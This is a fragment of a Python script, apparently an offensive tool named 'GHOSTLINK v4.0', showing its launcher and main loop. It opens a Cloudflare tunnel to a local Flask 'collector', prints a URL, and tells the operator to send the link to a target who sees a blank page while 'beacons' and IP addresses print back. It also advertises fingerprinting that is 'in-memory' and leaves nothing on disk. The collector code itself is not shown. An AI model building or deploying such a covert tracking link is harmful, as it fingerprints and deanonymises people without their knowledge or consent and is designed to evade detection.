        if _TUNNEL: _TUNNEL.stop()
    except Exception:
        pass
    ok("Tunnel closed")
    ok("Nothing was written to disk")
    sys.exit(0)

_TUNNEL = None

def main():
    global _TUNNEL
    os.system('clear')
    print()
    print(f"  {C.MAG}{C.B}╔══════════════════════════════════════════════════════════════╗{C.NC}")
    print(f"  {C.MAG}{C.B}║  GHOSTLINK v4.0                                              ║{C.NC}")
    print(f"  {C.MAG}{C.B}╚══════════════════════════════════════════════════════════════╝{C.NC}")
    print()
    print(f"  {C.DIM}Zero-latency fingerprinting · In-memory · Auto-tunnel{C.NC}")
    print()

    if not shutil.which("cloudflared"):
        err("cloudflared not installed")
        info("Install:")
        print(f"    {C.CYN}wget -q https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64 -O /tmp/cfd{C.NC}")
        print(f"    {C.CYN}sudo mv /tmp/cfd /usr/local/bin/cloudflared && sudo chmod +x /usr/local/bin/cloudflared{C.NC}")
        return

    # Register shutdown early so we always clean up
    signal.signal(signal.SIGINT, shutdown)
    signal.signal(signal.SIGTERM, shutdown)

    port = pick_port()
    print(f"  {C.DIM}Local port:{C.NC} {C.B}{port}{C.NC}")
    print()

    spinner_step("Building blank page", 0.3)
    spinner_step("Optimizing collector", 0.3)
    spinner_step("Spawning Flask (threaded)", 0.2)

    _TUNNEL = CloudflareTunnel(port)
    spinner_step("Opening Cloudflare tunnel", 1.0)

    if not _TUNNEL.start():
        err("Tunnel failed")
        return

    print()
    print(f"  {C.GRN}{C.B}╔══════════════════════════════════════════════════════════════╗{C.NC}")
    print(f"  {C.GRN}{C.B}║  🚀  LIVE                                                    ║{C.NC}")
    print(f"  {C.GRN}{C.B}╚══════════════════════════════════════════════════════════════╝{C.NC}")
    print()
    print(f"  {C.DIM}URL:{C.NC}")
    print(f"  {C.B}{C.CYN}{_TUNNEL.url}{C.NC}")
    print()
    print(f"  {C.DIM}Send link → page is blank → beacons print here.{C.NC}")
    print(f"  {C.DIM}Ctrl+C to stop. Nothing is written to disk.{C.NC}")
    print()
    hr(64)

    def run_flask():
        lg = logging.getLogger('werkzeug')
        lg.setLevel(logging.CRITICAL)
        try:
            app.run(host="127.0.0.1", port=port, debug=False,
                    use_reloader=False, threaded=True)
        except Exception:
            pass

    threading.Thread(target=run_flask, daemon=True).start()

    start = time.time()
    while not SHUTTING_DOWN.is_set():
        try:
            time.sleep(30)
        except KeyboardInterrupt:
            shutdown()
            return
        if SHUTTING_DOWN.is_set(): break
        with STATE_LOCK:
            h = STATE["hits_total"]
            u = len(STATE["unique_ips"])
            b = sum(len(v) for v in STATE["beacons"].values())
        elapsed = int(time.time() - start)
        mm, ss = divmod(elapsed, 60)
        _line(f"  {C.DIM}· {mm}m{ss}s uptime · {h} hits · {u} unique · {b} beacons{C.NC}")

if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        shutdown()
    except Exception as e:
        print(f"\n  {C.RED}Fatal: {e}{C.NC}\n")
        sys.exit(1)
